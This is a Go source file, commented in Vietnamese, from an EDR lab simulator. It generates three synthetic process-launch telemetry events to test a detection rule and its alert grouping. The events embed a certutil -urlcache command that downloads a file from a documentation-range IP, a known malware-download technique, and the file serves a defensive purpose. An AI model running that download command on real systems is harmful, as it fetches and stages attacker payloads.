package agentsim

import (
	"context"
	"fmt"
	"time"

	"google.golang.org/protobuf/proto"

	uplinkv1 "github.com/duongbui234/edr-server-go/gen/edr/lab/uplink/v1"
)

// certutilAttempts là số lần chạy certutil của kịch bản: ba sự kiện phải gộp thành
// một cảnh báo có số lần 3 (LLD 06.16 mục 13).
const certutilAttempts = 3

// CertutilRecords sinh ba bản ghi TelemetryItemV1 của kịch bản certutil trên KT-05,
// đã mã hoá protobuf: một người chạy certutil -urlcache ba lần để tải cùng một tệp.
// certutil là công cụ chứng chỉ có sẵn của Windows, kẻ tấn công hay mượn nó để tải mã
// độc. Luật mẫu của Detection engine bắt đúng các sự kiện này.
//
// Không nhận tham số nào: giờ phát sinh cố định như KT05Records, nên mọi lần chạy cho
// cùng byte và ba sự kiện luôn nằm trong một cửa sổ gộp, kể cả khi lab chạy đúng lúc
// cửa sổ của ngày hôm nay vừa đổi. Địa chỉ tải nằm trong dải tài liệu (RFC 5737),
// không trỏ tới máy thật.
//
// Trả ba bản ghi theo thứ tự thời gian; lỗi khi mã hoá lỗi.
func CertutilRecords() ([][]byte, error) {
	items := make([][]byte, 0, certutilAttempts)
	for n := range certutilAttempts {
		at := kt05Epoch.Add(time.Duration(n*5) * time.Second).UnixMilli()
		item, err := proto.MarshalOptions{Deterministic: true}.Marshal(&uplinkv1.TelemetryItemV1{
			EventTimeUnixMs: at,
			Body: &uplinkv1.TelemetryItemV1_Process{Process: &uplinkv1.ProcessActivityV1{
				Operation:         uplinkv1.ProcessActivityV1_OPERATION_LAUNCH, // Khởi chạy: activity_id 1 mà luật đòi.
				Pid:               uint32(4100 + n*4),                          // #nosec G115 -- ba giá trị nhỏ. Mỗi lần chạy một tiến trình riêng.
				ParentPid:         4000,                                        // Cùng một cửa sổ cmd.exe.
				CreatedTimeUnixMs: at,
				Image:             &uplinkv1.FileObservationV1{Path: `C:\Windows\System32\certutil.exe`},
				CmdLine:           `certutil.exe -urlcache -split -f http://192.0.2.77/update.bin C:\Users\Public\update.bin`,
				Account:           `KT05\ketoan01`,
			}},
		})
		if err != nil {
			return nil, fmt.Errorf("mã hoá bản ghi certutil: %w", err)
		}
		items = append(items, item)
	}
	return items, nil
}

// RunCertutil chạy kịch bản certutil: đăng ký nếu chưa, xếp ba bản ghi của
// CertutilRecords vào hàng đợi rồi gửi tới khi nhận Ack. Cả ba đi trong một lô.
//
// Chạy lại trên cùng tệp trạng thái là ba lần tấn công mới: số thứ tự khác nên
// event_id khác, dù nội dung giống hệt.
//
// Tham số, báo cáo và lỗi như RunKT05.
func RunCertutil(ctx context.Context, cfg Config, st *State) (KT05Report, error) {
	items, err := CertutilRecords()
	if err != nil {
		return KT05Report{}, err
	}
	return sendTelemetry(ctx, cfg, st, items)
}
